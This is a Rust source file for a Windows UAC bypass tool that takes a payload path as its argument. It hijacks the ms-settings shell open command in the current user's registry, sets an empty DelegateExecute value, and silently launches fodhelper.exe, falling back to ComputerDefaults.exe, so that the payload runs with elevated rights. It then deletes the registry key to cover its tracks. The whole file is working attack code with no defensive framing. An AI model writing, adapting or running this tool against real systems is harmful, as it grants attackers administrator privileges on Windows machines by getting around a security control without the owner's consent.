use std::env;
use std::process::Command;
use std::thread;
use std::time::Duration;
use winreg::enums::*;
use winreg::RegKey;

fn main() {
    let args: Vec<String> = env::args().collect();
    let payload = if args.len() >= 2 {
        args[1].clone()
    } else {
        eprintln!("[!] Usage: uac.exe <payload_path>");
        std::thread::sleep(std::time::Duration::from_millis(500));
        std::process::exit(1);
    };

    if let Err(e) = run_bypass(&payload) {
        eprintln!("[!] UAC bypass failed: {}", e);
        std::thread::sleep(std::time::Duration::from_millis(1000));
        std::process::exit(1);
    }
    
    // Final wait to ensure Oracle Watcher grabs the last bits of output
    std::thread::sleep(std::time::Duration::from_millis(1000));
}

fn run_bypass(payload: &str) -> std::io::Result<()> {
    println!("[*] Initializing registry hijack for payload: {}", payload);
    let hkcu = RegKey::predef(HKEY_CURRENT_USER);
    let path = r"Software\Classes\ms-settings\Shell\Open\command";
    
    // 1. Create registry key and set payload
    println!("[*] Creating registry key: HKCU\\{}", path);
    let (key, _) = hkcu.create_subkey(path)?;
    thread::sleep(Duration::from_millis(100));
    
    // Use cmd /c to ensure the stager runs even if file associations are wonky
    let full_command = format!("cmd.exe /c \"{}\"", payload);
    println!("[*] Setting (Default) value to: {}", full_command);
    key.set_value("", &full_command)?;
    thread::sleep(Duration::from_millis(100));
    
    // DelegateExecute must be an empty string but present
    key.set_value("DelegateExecute", &"")?;
    thread::sleep(Duration::from_millis(100));
    
    println!("[+] Registry hijacked successfully.");

    // 2. Trigger fodhelper
    println!("[*] Spawning fodhelper.exe to trigger elevation...");
    #[cfg(windows)]
    {
        use std::os::windows::process::CommandExt;
        
        let _ = Command::new("cmd.exe")
            .args(&["/c", "fodhelper.exe"])
            .creation_flags(0x08000000)
            .spawn()?;
        
        println!("[*] Fodhelper spawned. Waiting for elevation...");
        thread::sleep(Duration::from_secs(4));
        
        println!("[*] Attempting backup trigger: ComputerDefaults.exe");
        let _ = Command::new("cmd.exe")
            .args(&["/c", "ComputerDefaults.exe"])
            .creation_flags(0x08000000)
            .spawn();
        
        thread::sleep(Duration::from_secs(2));
    }
    
    println!("[*] Cleaning up registry...");
    let classes_path = r"Software\Classes\ms-settings";
    let _ = hkcu.delete_subkey_all(classes_path);
    println!("[+] Cleanup complete.");
    
    Ok(())
}
